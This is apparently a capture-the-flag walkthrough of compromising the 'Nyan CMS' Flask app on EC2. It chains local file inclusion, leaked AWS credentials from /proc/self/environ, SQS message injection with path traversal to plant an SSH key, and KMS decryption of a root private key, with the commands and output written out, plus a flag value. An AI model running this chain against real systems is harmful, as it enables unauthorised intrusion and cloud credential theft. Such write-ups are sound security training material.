## Objective

obtain initial foothold and escalate privileges within the EC2 instance running the application.

## Step 1 — Recon

```bash
nmap -Pn -p- --min-rate 1000 -T4 <target-ip >

```

**Result**

```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-11 13:33 EAT
Nmap scan report for ec2-X-X-X-X.<region>.compute.amazonaws.com (<IP ADDRESS>)
Host is up (0.22s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
8080/tcp open  http-proxy

Nmap done: 1 IP address (1 host up) scanned in 131.52 seconds
```

Found: `22/tcp ssh`, `8080/tcp http-proxy` (Werkzeug/Flask, Python 3.12.3)

```bash
curl -i http://<public-ip-address >:8080/
```

**Result**

```html
Server: Werkzeug/3.0.1 Python/3.12.3 Date: Fri, 11 Dec 2026 10:50:16 GMT
<----------------------- Content-Type: text/html; charset=utf-8 Content-Length:
2070 Connection: close

<!DOCTYPE html>
<html lang="en">
  <head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>Nyan CMS ♡ Home</title>
    <link rel="stylesheet" href="/static/style.css" />
  </head>
  <body>
    <div class="site-wrapper">
      <nav class="navbar">
        <a href="/" class="logo">♡ Nyan CMS</a>
        <div class="nav-links">
          <a href="/">Home</a>
          <a href="/editor">Editor</a>
        </div>
      </nav>

      <main class="home-content">
        <div class="hero-box">
          <div class="sparkle">✧･ﾟ: *✧･ﾟ:*</div>

          <pre class="ascii-cat">
 /\_/\
( o.o )
 > ^ <
                </pre
          >

          <h1>Nyan CMS</h1>

          <p class="subtitle">Helping you make the cutest retro sites.</p>

          <div class="decoration">♡ ───────── ♡</div>

          <a href="/editor" class="cute-button"> Enter the Editor ✿ </a>

          <p class="tiny-text">✧ A little corner of the internet ✧</p>
        </div>

        <section class="about-box">
          <h2>♡ About Nyan CMS</h2>

          <p>
            Welcome to Nyan CMS! A tiny and adorable content management system
            made for people who love retro websites, pastel colors, and the
            nostalgic feeling of the old internet.
          </p>

          <p>
            Create your own little corner of the web, experiment with HTML, and
            let your creativity run wild!
          </p>
        </section>

        <footer>
          <p>Made with ♡ by <strong>LainIllusion</strong></p>
          <p class="footer-small">© 2026 Nyan CMS · Stay cute!</p>
        </footer>
      </main>
    </div>
  </body>
</html>
```

Revealed **Nyan CMS**, a Flask app with routes `/` and `/editor`.

## Step 2 — Found the LFI

```bash
gobuster dir -u http://<public-ip-address >:8080/ -w /usr/share/dirb/wordlists/common.txt -t 50
```

`/editor` uses a `file=` GET parameter (`/editor?file=test.html`) that's injectable.

```bash
curl -s "http://<public-ip-address >:8080/editor?file=/etc/passwd"
```

### LFI Confirmation — Absolute Path Bypass

Testing relative traversal (`../../../../etc/passwd`) returned "File not found," but an **absolute path** worked directly — indicating the backend likely uses `os.path.join(base, filename)`,
which in Python discards `base` entirely when `filename` is absolute.

```
root:x:0:0:root:/root:/bin/bash
...
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
gregor:x:1001:1001::/home/gregor:/bin/bash
```

**Finding:** LFI confirmed. Two non-system user accounts identified: `ubuntu`, `gregor`.

## Step 3 — Identified process context

```bash
curl -s "http://<public-ip-address >:8080/editor?file=/proc/self/status"
```

**Result**

```
.....
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
.....
```

-> App runs as `www-data` (Uid 33). Explains why `/home/ubuntu/user.txt` and `/home/gregor/user.txt` returned 500s (permission denied, not missing).

```bash
curl -s "http://<public-ip-address >:8080/editor?file=/proc/self/cmdline" | tr '\0' ' '
```

**Results**

```
....
            <label for="content">Your text</label>

            <textarea
                id="content"
                name="content"
                placeholder="Start writing your masterpiece here... ฅ^•ﻌ•^ฅ"
                spellcheck="false"
            >/usr/bin/python3 /opt/nyan-cms/app.py </textarea>  <--------------

            <div class="editor-footer">

                <span class="editor-hint">
                    ✧ Changes are saved to your content folder.
                </span>

                <button type="submit" class="cute-button">
                    ♡ Save File
                </button>

            </div>
....

```

-> App path: `/opt/nyan-cms/app.py`

## Step 4 — Leaked AWS credentials

```bash
curl -s "http://<public-ip-address >:8080/editor?file=/proc/self/environ" | tr '\0' '\n'
```

-> Leaked `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, region `us-east-1` for IAM user **`web`**.

```bash
export AWS_ACCESS_KEY_ID=<AWS_ACCESS_KEY_ID>
export AWS_SECRET_ACCESS_KEY=<AWS_SECRET_ACCESS_KEY>
export AWS_DEFAULT_REGION=<region>
```

```bash
aws sts get-caller-identity

# Result
{
    "UserId": "AIDA<17-alphanumeric-chars>",
    "Account": "<12-digit-account-id>",
    "Arn": "arn:aws:iam::<12-digit-account-id>:user/<username>"
}

```

-> `arn:aws:iam::xxxxxxxxxxxx:user/web`

## Step 5 — Enumerated IAM permissions (mostly dead ends)

Tried and got **explicit deny** on: `iam:GetUser`, S3 `ListAllMyBuckets`, `secretsmanager:ListSecrets`, `ssm:DescribeParameters`/`GetParametersByPath`, `ec2:DescribeInstances`.

**The one that worked:**

```bash
aws sqs list-queues

# Result
{
    "QueueUrls": [
        "https://sqs.us-east-1.amazonaws.com/<account-id>/reports"
    ]
}

```

-> `https://sqs.us-east-1.amazonaws.com/<account-id>/reports`

_(Side note: also tried overwriting `/opt/nyan-cms/app.py` with a reverse-shell payload hoping Werkzeug's auto-reloader would pick it up — no result, abandoned in favor of the SQS path.)_

## Step 6 — SQS message injection -> gregor's authorized_keys

```bash
ssh-keygen -q -N '' -f /tmp/sshkey

aws sqs send-message \
  --queue-url 'https://sqs.us-east-1.amazonaws.com/<account-id>/reports' \
  --message-body "filename=../.ssh/authorized_keys, content=$(cat /tmp/sshkey.pub)" \
  --region us-east-1
```

**Result**

```
{
    "MD5OfMessageBody": "xxx",
    "MessageId": "xxx"
}
```

A cron job running as `gregor` (processing SQS messages, writing to `/home/gregor/reports/<filename>` without sanitizing path traversal) wrote pubkey into `~/.ssh/authorized_keys`.

```bash
ssh gregor@<public-ip-address > -i /tmp/sshkey
```

**Shell as gregor obtained.**

## Step 7 — User flag

```bash
cat ~/user.txt
```

**USER FLAG: `6455efc98c9902567ebaccc61dc17124`**

## Step 8 — Gregor's own AWS creds -> S3

```bash
cat ~/.aws/credentials

# Result
[default]
aws_access_key_id=<aws_access_key_id>
aws_secret_access_key=<aws_secret_Access_key>


aws sts get-caller-identity

# Result
{
    "UserId": "AIDA<17-alphanumeric-chars>",
    "Account": "<12-digit-account-id>",
    "Arn": "arn:aws:iam::<12-digit-account-id>:user/<username>"
}

aws s3 ls

# Result
2026-12-11 10:28:08 backups-xxxx

```

-> IAM user `gregor`, bucket `backups-xxx`

```bash
aws s3 ls s3://backups-xxx --recursive

# Result
2026-12-11 10:28:13        897 access.enc
2026-12-11 10:28:08       5057 nyan-cms/nyan-cms-build.zip
```

-> `access.enc` (897 bytes), `nyan-cms/nyan-cms-build.zip` (likely just app source backup, not relevant)

---

**Step 9 — Download and inspect `access.enc`**

```bash
aws s3 cp s3://backups-xxx/access.enc /tmp/access.enc
cat /tmp/access.enc

# Result
{
    "CiphertextBlob": "<base64-encoded-encrypted-string>",
    "KeyId": "arn:aws:kms:<region>:<12-digit-account-id>:key/<key-uuid>",
    "EncryptionAlgorithm": "SYMMETRIC_DEFAULT"
}
```

**Step 10 — KMS decrypt**

```bash
aws kms decrypt \
  --ciphertext-blob fileb://<(python3 -c "import json; print(json.load(open('/tmp/access.enc'))['CiphertextBlob'])" | base64 -d) \
  --output text --query Plaintext | base64 -d

  # Result
-----BEGIN OPENSSH PRIVATE KEY-----
<base64-encoded-key-data-wrapped-at-70-chars>
-----END OPENSSH PRIVATE KEY-----


```

**Step 11 — Save decrypted key, SSH as root**

```bash
cat > /tmp/rootkey << 'EOF'
<paste decrypted private key here>
EOF
chmod 600 /tmp/rootkey
ssh root@localhost -i /tmp/rootkey
```

**Step 12 — Root flag**

```bash
cat /root/root.txt
```

---
